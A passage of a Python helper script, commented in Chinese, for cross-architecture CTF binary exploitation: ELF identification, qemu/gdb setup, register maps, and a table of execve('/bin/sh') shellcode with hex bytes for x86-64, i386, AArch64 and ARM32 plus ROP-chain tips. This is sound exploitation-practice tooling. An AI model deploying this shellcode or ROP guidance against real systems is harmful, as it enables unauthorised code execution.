#!/usr/bin/env python3
"""pwn-cross-arch-mips-arm 辅助脚本 —— 跨架构 ELF 识别 / qemu-user 联调命令 / 传参寄存器映射 / exp 骨架生成（零第三方依赖）。

子命令：
  identify   解析 ELF 的 EI_CLASS/EI_DATA/e_machine/e_flags/PT_INTERP → 架构名 + 端序 + ABI 口径，
             给 qemu-<arch> 名、gdb-multiarch 的 set architecture 名、推荐 -L 库根、
             payload 打包注意（大端字段/Thumb 位/硬浮点）；--json 出结构体
  qemu-cmd   生成 qemu-user + gdb-multiarch 联调命令：`-g PORT -L LIB` 与 `QEMU_LD_PREFIX` 两种写法，
             `-strace` 变体，并可按 --bp 导 .gdb 脚本（b *ADDR / x/20i $pc / info registers / p/x $lr|$ra）
  regmap     传参寄存器映射表：syscall 号寄存器/传参寄存器/返回寄存器/返回地址寄存器 +
             execve("/bin/sh") 的字节级 shellcode（AArch64/ARM32 完整字节，MIPS/RISC-V 汇编骨架）
  gen-exp    --arch 生成 pwntools exp 骨架：context.arch/endian/bits + qemu process 骨架 +
             该架构的 ROP 链骨架注释（AArch64 ldp/stp 对齐、MIPS delay slot、ARM Thumb 位、RISC-V 2 字节 gadget）
  selftest   内存断言（不落盘、不联网），全过返回 0

示例：
  python3 helper.py identify --elf ./busybox-mipsel --json
  python3 helper.py qemu-cmd --elf ./aarch64_heap --port 1234 --lib /usr/aarch64-linux-gnu --gdb-script --out artifacts/x.gdb
  python3 helper.py regmap --arch aarch64
  python3 helper.py gen-exp --arch mips --offset 0x28 --lib /usr/mips-linux-gnu --out artifacts/exp_mips.py
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import re
import struct
import sys

# ------------------------------------------------------------------ ELF 常量

EI_CLASS_NAME = {1: "ELF32", 2: "ELF64"}
EI_DATA_NAME = {0: "none", 1: "little", 2: "big"}
E_TYPE_NAME = {0: "NONE", 1: "REL", 2: "EXEC", 3: "DYN", 4: "CORE"}
OSABI_NAME = {0: "UNIX - System V", 1: "HP-UX", 2: "NetBSD", 3: "UNIX - GNU/Linux",
              6: "UNIX - Solaris", 9: "FreeBSD", 12: "OpenBSD", 97: "ARM - EABI"}

EM_386, EM_MIPS, EM_PPC, EM_ARM = 3, 8, 20, 40
EM_X86_64, EM_AARCH64, EM_RISCV = 62, 183, 243

MACHINE_NAME = {
    0: "NONE", 2: "SPARC", 3: "i386", 8: "MIPS", 20: "PowerPC", 21: "PowerPC64",
    40: "ARM", 42: "SuperH", 50: "IA-64", 62: "x86-64", 183: "AArch64",
    243: "RISC-V", 258: "LoongArch",
}

PT_LOAD, PT_DYNAMIC, PT_INTERP = 1, 2, 3
PT_NAMES = {0: "PT_NULL", 1: "PT_LOAD", 2: "PT_DYNAMIC", 3: "PT_INTERP", 4: "PT_NOTE",
            6: "PT_PHDR", 7: "PT_TLS", 0x6474E551: "PT_GNU_STACK", 0x6474E552: "PT_GNU_RELRO"}
DT_NULL, DT_NEEDED, DT_STRTAB, DT_STRSZ = 0, 1, 5, 10

# 架构档案表：qemu 名按端序分叉（mips/mipsel、arm/armeb），gdb 名按 gdb-multiarch 的
# `set architecture` 取值填（它认的是 gdb 内部 arch 串，不是 ELF 的 e_machine 名字）。
ARCH_PROFILE = {
    EM_X86_64: {"arch": "x86-64", "family": "x86", "pwntools": "amd64", "bits": 64,
                "gdb": "i386:x86-64", "qemu": {"le": "qemu-x86_64", "be": "qemu-x86_64"},
                "libroot": {"le": "", "be": ""}, "syscall_insn": "syscall"},
    EM_386: {"arch": "i386", "family": "x86", "pwntools": "i386", "bits": 32,
             "gdb": "i386", "qemu": {"le": "qemu-i386", "be": "qemu-i386"},
             "libroot": {"le": "", "be": ""}, "syscall_insn": "int 0x80"},
    EM_ARM: {"arch": "ARM", "family": "arm", "pwntools": "arm", "bits": 32,
             "gdb": "arm", "qemu": {"le": "qemu-arm", "be": "qemu-armeb"},
             "libroot": {"le": "/usr/arm-linux-gnueabihf", "be": "/usr/arm-linux-gnueabi"},
             "syscall_insn": "svc #0"},
    EM_AARCH64: {"arch": "AArch64", "family": "arm64", "pwntools": "aarch64", "bits": 64,
                 "gdb": "aarch64", "qemu": {"le": "qemu-aarch64", "be": "qemu-aarch64_be"},
                 "libroot": {"le": "/usr/aarch64-linux-gnu", "be": "/usr/aarch64_be-linux-gnu"},
                 "syscall_insn": "svc #0"},
    EM_MIPS: {"arch": "MIPS", "family": "mips", "pwntools": "mips", "bits": 32,
              "gdb": "mips", "qemu": {"le": "qemu-mipsel", "be": "qemu-mips"},
              "libroot": {"le": "/usr/mipsel-linux-gnu", "be": "/usr/mips-linux-gnu"},
              "syscall_insn": "syscall"},
    EM_RISCV: {"arch": "RISC-V", "family": "riscv", "pwntools": "riscv64", "bits": 64,
               "gdb": "riscv:rv64", "qemu": {"le": "qemu-riscv64", "be": "qemu-riscv64"},
               "libroot": {"le": "/usr/riscv64-linux-gnu", "be": ""},
               "syscall_insn": "ecall"},
}

# ---------------------------------------------------------------- e_flags 词典
# 这些位直接决定"能不能跑起来"和"payload 怎么打包"，不是装饰信息：
# ARM 的 ABI_FLOAT 决定要 armhf 还是 armel 库根；MIPS 的 ARCH 位决定 mips 还是 mips64 的 qemu。
EF_ARM = {
    0x00000001: "EF_ARM_RELEXEC", 0x00000002: "EF_ARM_HASENTRY",
    0x00000004: "EF_ARM_INTERWORK", 0x00000010: "EF_ARM_APCS_FLOAT",
    0x00000020: "EF_ARM_PIC", 0x00000040: "EF_ARM_ALIGN8",
    0x00000080: "EF_ARM_NEW_ABI", 0x00000100: "EF_ARM_OLD_ABI",
    0x00000200: "EF_ARM_ABI_FLOAT_SOFT", 0x00000400: "EF_ARM_ABI_FLOAT_HARD",
    0x00000800: "EF_ARM_MAVERICK_FLOAT", 0x00400000: "EF_ARM_LE8",
    0x00800000: "EF_ARM_BE8",
}
EF_MIPS_ARCH_NAME = {0: "unspecified", 1: "MIPS I", 2: "MIPS II", 3: "MIPS III", 4: "MIPS IV",
                     5: "MIPS V", 6: "MIPS32", 7: "MIPS64", 9: "MIPS32r2", 10: "MIPS64r2"}
EF_MIPS_ABI_NAME = {0x1000: "o32", 0x2000: "o64", 0x3000: "eabi32", 0x4000: "eabi64"}
EF_MIPS_FLAGS = {0x00000001: "EF_MIPS_CPIC", 0x00000002: "EF_MIPS_PIC",
                 0x00000004: "EF_MIPS_VENDOR", 0x00000020: "EF_MIPS_ABI2",
                 0x00000400: "EF_MIPS_NAN2008", 0x00000800: "EF_MIPS_FP64"}
EF_RISCV_FLOAT = {0: "soft", 2: "single", 4: "double", 6: "quad"}

# ------------------------------------------------------- 传参/返回寄存器映射
# ret_addr_reg 那一列是"覆盖它就能控 PC"的寄存器：x86 走栈，ARM/RISC-V 走 lr/ra，
# MIPS 走 $ra 且有 delay slot。写 ROP 链前必须把这一格对齐，否则链子整体错位。
REGMAP = {
    "x86_64": {
        "arch": "x86-64", "bits": 64, "pwntools": "amd64", "endian": "little",
        "syscall_nr": "rax", "args": ["rdi", "rsi", "rdx", "r10", "r8", "r9"],
        "ret": "rax", "ret_addr": "栈（$rsp 指向的 8 字节）", "ret_addr_alias": "$rsp",
        "pc": "rip", "insn": "syscall", "sp": "rsp", "align": 16,
        "execve_nr": "59", "delay_slot": False,
    },
    "i386": {
        "arch": "i386", "bits": 32, "pwntools": "i386", "endian": "little",
        "syscall_nr": "eax", "args": ["ebx", "ecx", "edx", "esi", "edi", "ebp"],
        "ret": "eax", "ret_addr": "栈（$esp 指向的 4 字节）", "ret_addr_alias": "$esp",
        "pc": "eip", "insn": "int 0x80", "sp": "esp", "align": 16,
        "execve_nr": "11", "delay_slot": False,
    },
    "aarch64": {
        "arch": "AArch64", "bits": 64, "pwntools": "aarch64", "endian": "little",
        "syscall_nr": "x8", "args": ["x0", "x1", "x2", "x3", "x4", "x5"],
        "ret": "x0", "ret_addr": "x30（lr）", "ret_addr_alias": "$x30 / $lr",
        "pc": "pc", "insn": "svc #0", "sp": "sp", "align": 16,
        "execve_nr": "221", "delay_slot": False,
    },
    "arm": {
        "arch": "ARM32", "bits": 32, "pwntools": "arm", "endian": "little",
        "syscall_nr": "r7", "args": ["r0", "r1", "r2", "r3", "r4", "r5"],
        "ret": "r0", "ret_addr": "lr（r14）", "ret_addr_alias": "$lr / $r14",
        "pc": "pc（r15）", "insn": "svc #0", "sp": "sp（r13）", "align": 8,
        "execve_nr": "11", "delay_slot": False,
    },
    "mips": {
        "arch": "MIPS o32", "bits": 32, "pwntools": "mips", "endian": "little",
        "syscall_nr": "$v0（$2）", "args": ["$a0（$4）", "$a1（$5）", "$a2（$6）", "$a3（$7）"],
        "ret": "$v0（$2）", "ret_addr": "$ra（$31）", "ret_addr_alias": "$ra / $31",
        "pc": "$pc（架构上无通用 PC 寄存器；gdb 里可读）", "insn": "syscall", "sp": "$sp（$29）",
        "align": 8,
        "execve_nr": "4011（o32）", "delay_slot": True,
    },
    "riscv64": {
        "arch": "RISC-V RV64", "bits": 64, "pwntools": "riscv64", "endian": "little",
        "syscall_nr": "a7（x17）", "args": ["a0（x10）", "a1（x11）", "a2（x12）",
                                            "a3（x13）", "a4（x14）", "a5（x15）"],
        "ret": "a0（x10）", "ret_addr": "ra（x1）", "ret_addr_alias": "$ra / $x1",
        "pc": "pc", "insn": "ecall", "sp": "sp（x2）", "align": 16,
        "execve_nr": "221", "delay_slot": False,
    },
}
REG_ALIASES = {"amd64": "x86_64", "x86-64": "x86_64", "x64": "x86_64", "arm64": "aarch64",
               "mipsel": "mips", "mips32": "mips", "aarch32": "arm", "arm32": "arm",
               "riscv": "riscv64", "rv64": "riscv64"}

# REGMAP 的键 → EM_* 号，反查 qemu/gdb/库根时走同一张 ARCH_PROFILE，避免两处口径漂移
REGMAP_TO_EM = {"x86_64": EM_X86_64, "i386": EM_386, "arm": EM_ARM,
                "aarch64": EM_AARCH64, "mips": EM_MIPS, "riscv64": EM_RISCV}

# ----------------------------------------------------- execve("/bin/sh") 骨架
# 字节是手算编码（AArch64: MOVZ/MOVK/STR/ORR/SVC 的定长 32 位编码；ARM32: A32 定长编码），
# 不依赖任何汇编器。落到真机前必须按目标内核/ABI 复核 syscall 号：
# ARM 的 OABI/EABI 差一个偏移，MIPS 的 o32/n32/n64 syscall 号完全不同。
SHELLCODE = {
    "x86_64": {
        "name": "execve(\"/bin/sh\", 0, 0)",
        "abi_note": "x86-64 Linux: __NR_execve = 59，号走 rax，参数 rdi/rsi/rdx，syscall。",
        "asm": [
            "xor  rsi, rsi                  ; argv = NULL",
            "push rsi",
            "movabs rdi, 0x68732f2f6e69622f ; \"/bin//sh\"",
            "push rdi",
            "push rsp",
            "pop  rdi                       ; rdi = &\"/bin//sh\"",
            "push 0x3b",
            "pop  rax                       ; __NR_execve = 59",
            "cdq                            ; rdx = 0",
            "syscall",
        ],
        "hex": "4831f656" "48bf2f62696e2f2f7368" "57545f" "6a3b58" "99" "0f05",
        "size": 23,
        "pitfall": "push 0x3b 那一步会把栈往下压 8 字节：若 shellcode 落在真实栈上且 rsp 已贴页边界，先 sub rsp 留余量。",
    },
    "i386": {
        "name": "execve(\"/bin/sh\", 0, 0)",
        "abi_note": "i386 Linux: __NR_execve = 11，号走 eax，参数 ebx/ecx/edx，int 0x80。",
        "asm": [
            "xor  eax, eax        ; eax = 0",
            "push eax",
            "push 0x68732f2f      ; \"//sh\"",
            "push 0x6e69622f      ; \"/bin\"",
            "mov  ebx, esp        ; ebx = &\"/bin//sh\"",
            "mov  ecx, eax        ; argv = NULL",
            "mov  edx, eax        ; envp = NULL",
            "mov  al, 0x0b        ; __NR_execve = 11",
            "int  0x80",
        ],
        "hex": "31c0" "50" "682f2f7368" "682f62696e" "89e3" "89c1" "89c2" "b00b" "cd80",
        "size": 23,
        "pitfall": "int 0x80 只认 32 位 ABI：要是目标跑在 x86-64 内核上，用 int 0x80 时寄存器必须是 32 位口径"
                   "（r8-r15 的高位会被忽略），别拿 64 位 syscall 号的表来查。",
    },
    "aarch64": {
        "name": "execve(\"/bin/sh\", 0, 0)",
        "abi_note": "AArch64 Linux: __NR_execve = 221，号走 x8，参数 x0/x1/x2，svc #0。需按目标内核/ABI 调整。",
        "asm": [
            "movz x0, #0x622f          ; \"/b\"",
            "movk x0, #0x6e69, lsl #16 ; \"in\"",
            "movk x0, #0x732f, lsl #32 ; \"/s\"",
            "movk x0, #0x0068, lsl #48 ; \"h\\0\"",
            "str  x0, [sp, #-8]!      ; 字符串落栈（先减 sp 再写）",
            "mov  x0, sp              ; x0 = &\"/bin/sh\"",
            "mov  x1, xzr             ; argv = NULL",
            "mov  x2, xzr             ; envp = NULL",
            "mov  x8, #221            ; __NR_execve",
            "svc  #0",
        ],
        "hex": "e0458cd2" "20cdadf2" "e065cef2" "000de0f2" "e08f1ff8"
               "e0030091" "e1031faa" "e2031faa" "a81b80d2" "010000d4",
        "size": 40,
        "pitfall": "str 前置写会把 sp 减 8：若这条 shellcode 落在栈顶附近，先给 sp 留余量；另 sp 必须 16 字节对齐，"
                   "否则紧邻的 stp/ldp 触发 alignment fault。",
    },
    "arm": {
        "name": "execve(\"/bin/sh\", 0, 0)",
        "abi_note": "ARM EABI: __NR_execve = 11，号走 r7，参数 r0/r1/r2，svc #0。OABI 下号是 0x90000b 且走 swi —— 需按目标内核/ABI 调整。",
        "asm": [
            "add r0, pc, #12   ; r0 = 当前+8+12 = 字符串地址",
            "eor r1, r1, r1    ; argv = NULL",
            "eor r2, r2, r2    ; envp = NULL",
            "mov r7, #11       ; __NR_execve",
            "svc #0",
            ".ascii \"/bin/sh\\0\"",
        ],
        "hex": "0c008fe2" "011021e0" "022022e0" "0b70a0e3" "000000ef" "2f62696e" "2f736800",
        "size": 28,
        "pitfall": "pc 读值 = 当前指令地址 + 8（ARM 流水线口径），add 的立即数要按这个基线算；"
                   "Thumb 状态下 ldr r0,[pc,#n] 的对齐口径又不一样（pc 对齐到 4）。",
    },
    "mips": {
        "name": "execve(\"/bin/sh\", 0, 0)",
        "abi_note": "MIPS o32: __NR_execve = 4011（0xFAB），号走 $v0，参数 $a0-$a3，syscall。n32/n64 号不同 —— 需按目标内核/ABI 调整。",
        "asm": [
            "# 手写 MIPS 版必须先解决两件事：1) 字符串地址怎么自定位（$pc 不可直接读，"
            "用 bal 存 $ra 再 $ra-?)；2) syscall 的 delay slot 里放 nop。",
            "bal  getpc          ; $ra = 下一条地址，借它定位字符串",
            " nop                ; delay slot 必须填",
            "getpc:",
            " addiu $a0, $ra, 0x18 ; 指向后面的 \"/bin/sh\"",
            " li    $a1, 0         ; argv = NULL",
            " li    $a2, 0         ; envp = NULL",
            " li    $v0, 4011      ; __NR_execve (o32)",
            " syscall",
            " nop                 ; syscall 的 delay slot",
            " .ascii \"/bin/sh\\0\"",
        ],
        "hex": "",
        "size": 0,
        "pitfall": "MIPS 的 syscall/jr 都有 delay slot：shellcode 里每条跳转后那条指令会被先执行，"
                   "链子上要占额外一格（8 字节）。另外 I-Cache 不同步，落到可写页后需要 cacheflush 才能执行。",
    },
    "riscv64": {
        "name": "execve(\"/bin/sh\", 0, 0)",
        "abi_note": "RISC-V Linux: __NR_execve = 221（与 AArch64 巧合相同），号走 a7，参数 a0/a1/a2，ecall。需按目标内核/ABI 调整。",
        "asm": [
            "# RV64 用 lui+addi 拆开 64 位常量要小心符号扩展（addi 的 imm 是 12 位有符号）：",
            "# 安全做法是 li 伪指令交给汇编器，或用 lui/slli/srli 组合后 sd 到栈。",
            "addi sp, sp, -16",
            "li   a0, 0x0068732f6e69622f   ; \"/bin/sh\\0\"（汇编器展开成多条 lui/addi）",
            "sd   a0, 0(sp)",
            "mv   a0, sp",
            "li   a1, 0",
            "li   a2, 0",
            "li   a7, 221",
            "ecall",
        ],
        "hex": "",
        "size": 0,
        "pitfall": "RV64GC 下的 ecall 本身是 4 字节（0x00000073），但相邻指令可能是 2 字节压缩指令，"
                   "所以栈上的 shellcode 长度/偏移不能按 4 字节整齐假设。",
    },
}

# ------------------------------------------------------------------ 通用

def sha256(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


class HelperError(Exception):
    """带中文 message 的失败；CLI 层统一转退出码 2。"""


def localize_path(path: str) -> str:
    """/mnt/c/... 是 WSL 视角；脚本多在 Windows 侧跑，映射回盘符再读，输出里仍用调用者原路径。"""
    m = re.match(r"^/mnt/([A-Za-z])/(.*)$", path or "")
    if m and os.name == "nt":
        return "%s:\\%s" % (m.group(1).upper(), m.group(2).replace("/", "\\"))
    return path


def load_binary(path: str) -> bytes:
    if not path:
        raise HelperError("未给文件路径")
    real = localize_path(path)
    try:
        with open(real, "rb") as fh:
            blob = fh.read()
    except FileNotFoundError:
        raise HelperError("文件不存在: %s" % path)
    except IsADirectoryError:
        raise HelperError("这是目录不是文件: %s" % path)
    except PermissionError:
        raise HelperError("没有读权限: %s" % path)
    except OSError as exc:
        raise HelperError("读取失败: %s (%s)" % (path, exc))
    if not blob:
        raise HelperError("文件为空: %s" % path)
    return blob


def hx(v) -> str:
    return "0x%x" % v if isinstance(v, int) else str(v)


# ------------------------------------------------------------------ ELF 解析

class Elf:
    """只读 ELF 访问器：够 identify/qemu-cmd 用（头 + 程序头 + PT_INTERP + DT_NEEDED）。"""

    def __init__(self, blob: bytes, path: str = "<mem>"):
        self.blob = blob
        self.path = path
        if len(blob) < 0x34:
            raise HelperError("文件太小，不是 ELF: %s（%d 字节）" % (path, len(blob)))
        if blob[:4] != b"\x7fELF":
            raise HelperError("不是 ELF（魔数 %s，期望 7f 45 4c 46）: %s"
                              % (blob[:4].hex(" "), path))
        ei_class = blob[4]
        ei_data = blob[5]
        if ei_class not in EI_CLASS_NAME:
            raise HelperError("EI_CLASS=%d 不认识: %s" % (ei_class, path))
        if ei_data not in (1, 2):
            raise HelperError("EI_DATA=%d 不认识: %s" % (ei_data, path))
        self.bits = 64 if ei_class == 2 else 32
        self.encoding = EI_DATA_NAME[ei_data]
        self.endian = "<" if ei_data == 1 else ">"
        self.word = 8 if self.bits == 64 else 4
        self._header()
        self._phdrs()
        self.interp = self._interp()
        self.needed = self._needed()

    def _u(self, fmt, off):
        try:
            return struct.unpack_from(self.endian + fmt, self.blob, off)[0]
        except struct.error:
            raise HelperError("ELF 头部被截断（读 0x%x 处失败）: %s" % (off, self.path))

    def _header(self):
        self.e_type = self._u("H", 0x10)
        self.e_machine = self._u("H", 0x12)
        self.osabi = self.blob[7]
        if self.bits == 64:
            self.e_entry = self._u("Q", 0x18)
            self.e_phoff = self._u("Q", 0x20)
            self.e_flags = self._u("I", 0x30)
            self.e_phentsize = self._u("H", 0x36)
            self.e_phnum = self._u("H", 0x38)
        else:
            self.e_entry = self._u("I", 0x18)
            self.e_phoff = self._u("I", 0x1C)
            self.e_flags = self._u("I", 0x24)
            self.e_phentsize = self._u("H", 0x2A)
            self.e_phnum = self._u("H", 0x2C)

    def _phdrs(self):
        self.phdrs = []
        entsize = self.e_phentsize or (56 if self.bits == 64 else 32)
        for i in range(self.e_phnum):
            base = self.e_phoff + i * entsize
            if base + entsize > len(self.blob):
                break
            if self.bits == 64:
                rec = {"type": self._u("I", base), "flags": self._u("I", base + 4),
                       "offset": self._u("Q", base + 8), "vaddr": self._u("Q", base + 0x10),
                       "filesz": self._u("Q", base + 0x20), "memsz": self._u("Q", base + 0x28)}
            else:
                rec = {"type": self._u("I", base), "offset": self._u("I", base + 4),
                       "vaddr": self._u("I", base + 8), "filesz": self._u("I", base + 0x10),
                       "memsz": self._u("I", base + 0x14), "flags": self._u("I", base + 0x18)}
            rec["name"] = PT_NAMES.get(rec["type"], "PT_0x%x" % rec["type"])
            self.phdrs.append(rec)

    def _cstr(self, off, limit=256):
        if off is None or off < 0 or off >= len(self.blob):
            return ""
        end = self.blob.find(b"\x00", off, min(off + limit, len(self.blob)))
        if end < 0:
            end = min(off + limit, len(self.blob))
        return self.blob[off:end].decode("latin-1", "replace")

    def _interp(self):
        for p in self.phdrs:
            if p["type"] == PT_INTERP and p["filesz"]:
                return self._cstr(p["offset"], p["filesz"])
        return None

    def vaddr_to_off(self, vaddr):
        for p in self.phdrs:
            if p["type"] != PT_LOAD:
                continue
            if p["vaddr"] <= vaddr < p["vaddr"] + max(p["filesz"], 1):
                return p["offset"] + (vaddr - p["vaddr"])
        return None

    def _needed(self):
        dyn = None
        for p in self.phdrs:
            if p["type"] == PT_DYNAMIC:
                dyn = p
                break
        if dyn is None:
            return []
        ent = 2 * self.word
        strtab_v, strsz, wants = None, 0, []
        for i in range(dyn["filesz"] // ent):
            base = dyn["offset"] + i * ent
            fmt = "qQ" if self.bits == 64 else "iI"
            try:
                tag, val = struct.unpack_from(self.endian + fmt, self.blob, base)
            except struct.error:
                break
            if tag == DT_NULL:
                break
            if tag == DT_NEEDED:
                wants.append(val)
            elif tag == DT_STRTAB:
                strtab_v = val
            elif tag == DT_STRSZ:
                strsz = val
        if strtab_v is None:
            return []
        base_off = self.vaddr_to_off(strtab_v)
        if base_off is None:
            return []
        out = []
        for idx in wants:
            out.append(self._cstr(base_off + idx, strsz or 256))
        return out


# ------------------------------------------------------------ e_flags 解码

def decode_flags(machine, flags):
    """把 e_flags 拆成 [(name, value, note)]。这一列决定运行时选哪个库根、payload 怎么打包。"""
    rows = []
    if flags == 0:
        return [{"name": "(e_flags=0)", "value": "0x0",
                 "note": "该架构未在 e_flags 里放信息，ABI 只能从 EI_CLASS/PT_INTERP/DT_NEEDED 反推"}]
    if machine == EM_ARM:
        eabi = (flags >> 24) & 0xFF
        rows.append({"name": "EF_ARM_EABI_VER", "value": "0x%x" % eabi,
                     "note": {0: "未标注 EABI（可能是 OABI 老二进制，syscall 号口径不同）",
                              4: "EABI4", 5: "EABI5（现代 armhf/armel 全是这个）"}.get(
                                 eabi, "EABI%d" % eabi)})
        fo = flags & 0x600
        rows.append({"name": "EF_ARM_ABI_FLOAT", "value": "0x%x" % fo,
                     "note": {0x000: "未标注浮点 ABI（看 DT_NEEDED 的 ld-linux*.so.3 后缀判 armhf/armel）",
                              0x200: "soft-float → 用 /usr/arm-linux-gnueabi",
                              0x400: "hard-float → 用 /usr/arm-linux-gnueabihf",
                              0x600: "soft+hard 同时置位（异常组合，实测确认）"}.get(fo, "未知组合")})
        for bit, name in sorted(EF_ARM.items()):
            if flags & bit:
                rows.append({"name": name, "value": "0x%x" % bit, "note": ""})
    elif machine == EM_MIPS:
        arch = (flags >> 28) & 0xF
        rows.append({"name": "EF_MIPS_ARCH", "value": "0x%x" % arch,
                     "note": EF_MIPS_ARCH_NAME.get(arch, "未收录（实测确认）")})
        abi = flags & 0xF000
        rows.append({"name": "EF_MIPS_ABI", "value": "0x%x" % abi,
                     "note": EF_MIPS_ABI_NAME.get(abi, "0 → 由 EI_CLASS 推（32 位默认 o32，64 位默认 n64）")})
        for bit, name in sorted(EF_MIPS_FLAGS.items()):
            if flags & bit:
                note = ""
                if name == "EF_MIPS_ABI2":
                    note = "n32 ABI（32 位指针 + 64 位寄存器，qemu 也要用 -L 指到 n32 库根）"
                rows.append({"name": name, "value": "0x%x" % bit, "note": note})
    elif machine == EM_RISCV:
        rows.append({"name": "EF_RISCV_RVC", "value": "0x%x" % (flags & 1),
                     "note": "置位=启用 C 扩展 → gadget 可能落在 2 字节边界，反汇编/搜 gadget 要按 2 字节步进"})
        fa = flags & 0x6
        rows.append({"name": "EF_RISCV_FLOAT_ABI", "value": "0x%x" % fa,
                     "note": EF_RISCV_FLOAT.get(fa, "未知") + " _float ABI"})
        if flags & 0x8:
            rows.append({"name": "EF_RISCV_RVE", "value": "0x8", "note": "RV32E 精简寄存器组"})
        if flags & 0x10:
            rows.append({"name": "EF_RISCV_TSO", "value": "0x10", "note": "强制 TSO 内存序"})
    else:
        rows.append({"name": "(未拆解)", "value": "0x%x" % flags,
                     "note": "该架构 e_flags 语义不在本表内，按 0 处理"})
    return rows


# --------------------------------------------------------- 架构档案推导

def profile(machine, bits, encoding):
    """返回运行时口径：qemu 名 / gdb set architecture / -L 库根 / pwntools arch。"""
    base = ARCH_PROFILE.get(machine)
    if base is None:
        raise HelperError("不支持 e_machine=%d（%s）：本表只覆盖 x86/i386/ARM/AArch64/MIPS/RISC-V"
                          % (machine, MACHINE_NAME.get(machine, "?")))
    side = "be" if encoding == "big" else "le"
    qemu = base["qemu"][side] or base["qemu"]["le"]
    gdb = base["gdb"]
    pwn = base["pwntools"]
    libroot = base["libroot"][side] or base["libroot"]["le"]
    # 位宽修正：qemu 的 MIPS/RISC-V 二进制按指针宽分叉，64 位要换名字
    if machine == EM_MIPS and bits == 64:
        qemu = "qemu-mips64el" if side == "le" else "qemu-mips64"
        libroot = ("/usr/mips64el-linux-gnuabi64" if side == "le"
                   else "/usr/mips64-linux-gnuabi64")
        gdb = "mips:isa64" if side == "be" else "mips:isa64"
    if machine == EM_RISCV and bits == 32:
        qemu, gdb, pwn = "qemu-riscv32", "riscv:rv32", "riscv32"
        libroot = "/usr/riscv32-linux-gnu"
    return {"arch": base["arch"], "family": base["family"], "bits": bits,
            "pwntools": pwn, "gdb": gdb, "qemu": qemu, "libroot": libroot,
            "syscall_insn": base["syscall_insn"], "endian": encoding}


# ------------------------------------------------------------- identify

def identify_bytes(blob: bytes, path: str) -> dict:
    elf = Elf(blob, path)
    prof = profile(elf.e_machine, elf.bits, elf.encoding)
    kind = _kind(elf)
    flags = decode_flags(elf.e_machine, elf.e_flags)
    abi = _abi_summary(elf.e_machine, elf.e_flags, elf.encoding, elf.interp)
    notes = _notes(elf, prof, kind)
    return {
        "file": path,
        "size": len(blob),
        "sha256": sha256(blob),
        "elf_class": EI_CLASS_NAME.get(2 if elf.bits == 64 else 1),
        "ei_data": elf.encoding,
        "endian": elf.encoding,
        "machine_id": elf.e_machine,
        "machine": MACHINE_NAME.get(elf.e_machine, "EM_%d" % elf.e_machine),
        "bits": elf.bits,
        "type": E_TYPE_NAME.get(elf.e_type, "0x%x" % elf.e_type),
        "kind": kind,
        "pie": elf.e_type == 3 and bool(elf.interp),
        "static": elf.interp is None,
        "entry": hx(elf.e_entry),
        "osabi": OSABI_NAME.get(elf.osabi, "OSABI %d" % elf.osabi),
        "interp": elf.interp,
        "needed": elf.needed,
        "e_flags": {"raw": hx(elf.e_flags), "entries": flags},
        "abi": abi,
        "runtime": {
            "qemu": prof["qemu"],
            "qemu_lib_flag": ["-L", prof["libroot"]] if prof["libroot"] else [],
            "libroot": prof["libroot"],
            "libroot_exists": bool(prof["libroot"]) and os.path.isdir(localize_path(prof["libroot"])),
            "gdb_multiarch": prof["gdb"],
            "gdb_endian": "little" if elf.encoding == "little" else "big",
            "pwntools_arch": prof["pwntools"],
            "syscall_insn": prof["syscall_insn"],
        },
        "notes": notes,
    }


def _kind(elf: Elf):
    if elf.e_type == 2:
        return "static-exec" if elf.interp is None else "exec"
    if elf.e_type == 3:
        if elf.interp:
            return "pie"
        return "static-pie" if not elf.needed else "shared-lib"
    return "other:%s" % E_TYPE_NAME.get(elf.e_type, "?")


def _abi_summary(machine, flags, encoding, interp):
    """ABI 判定优先看 ELF 结构，其次才看 interp 文件名——顺序反了会被改名文件骗。"""
    abi = {"syscall_abi": None, "float": None, "extra": None}
    if machine == EM_ARM:
        eabi = (flags >> 24) & 0xFF
        abi["syscall_abi"] = "eabi%d" % eabi if eabi else "oabi(未标注)"
        fo = flags & 0x600
        abi["float"] = {0x200: "soft", 0x400: "hard", 0x600: "soft+hard"}.get(fo, "未标注")
        if abi["float"] == "未标注" and interp:
            abi["float"] = ("hard" if "gnueabihf" in interp else
                            "soft" if "gnueabi" in interp else "未标注")
            abi["extra"] = "浮点 ABI 由 PT_INTERP 文件名（%s）反推" % interp
    elif machine == EM_MIPS:
        abi_v = flags & 0xF000
        abi["syscall_abi"] = EF_MIPS_ABI_NAME.get(abi_v) or (
            "n32" if flags & 0x20 else "o32(32位默认)" if True else None)
        abi["extra"] = "o32: $a0-$a3 传参、返回地址 $ra、syscall/jr 均有 delay slot"
    elif machine == EM_AARCH64:
        abi["syscall_abi"] = "lp64"
    elif machine == EM_RISCV:
        abi["syscall_abi"] = "lp64d" if (flags & 0x6) == 4 else "lp64"
    elif machine in (EM_386, EM_X86_64):
        abi["syscall_abi"] = "i386" if machine == EM_386 else "sysv"
    return abi


def _notes(elf: Elf, prof: dict, kind: str):
    out = []
    if elf.encoding == "big":
        out.append("大端目标：所有多字节字段必须 p32(x, endian='big') / p64 同理；"
                   "pwntools context.endian 要显式设成 'big'，默认是 little。")
    if kind in ("static-exec", "static-pie"):
        out.append("静态链接（无 PT_INTERP）：qemu 不需要 -L，给了也无害；但目标里没有 libc 可泄露，"
                   "只能打 ROP/syscall 直出，别去算 libc base。")
    elif kind == "pie":
        if prof["libroot"]:
            out.append("动态 PIE：必须 -L %s，否则 ld.so 找不到；qemu-user 不模拟 ASLR，"
                       "加载基址每次一样，但仍要先泄露再算（别把本地基址当远端）。" % prof["libroot"])
        else:
            out.append("动态 PIE（x86 系）：在 x86 宿主上直接跑，不需要 -L；"
                       "跨架构跑同族目标时才要指交叉 sysroot。")
    elif kind == "shared-lib":
        out.append("这是共享库不是可执行文件：qemu 直跑会报 'No such file or directory' 之外的错误，"
                   "换可执行入口或写 loader 驱动。")
    if elf.e_machine == EM_ARM and (elf.e_entry & 1):
        out.append("e_entry 最低位 = 1：入口是 Thumb 代码；ROP 里跳 Thumb gadget 必须把地址 |1，"
                   "且 pop {r0, pc} 中的 pc 置低位才切得过去。")
    if elf.e_machine == EM_MIPS and elf.bits == 32:
        out.append("MIPS o32：$ra 是返回地址，但 jr/jalr 后面那条 delay slot 会先执行 —— "
                   "ROP 链每格按 8 字节（gadget + delay slot）排，别按 4 字节。")
    if elf.e_machine == EM_MIPS and (elf.e_flags & 0x20):
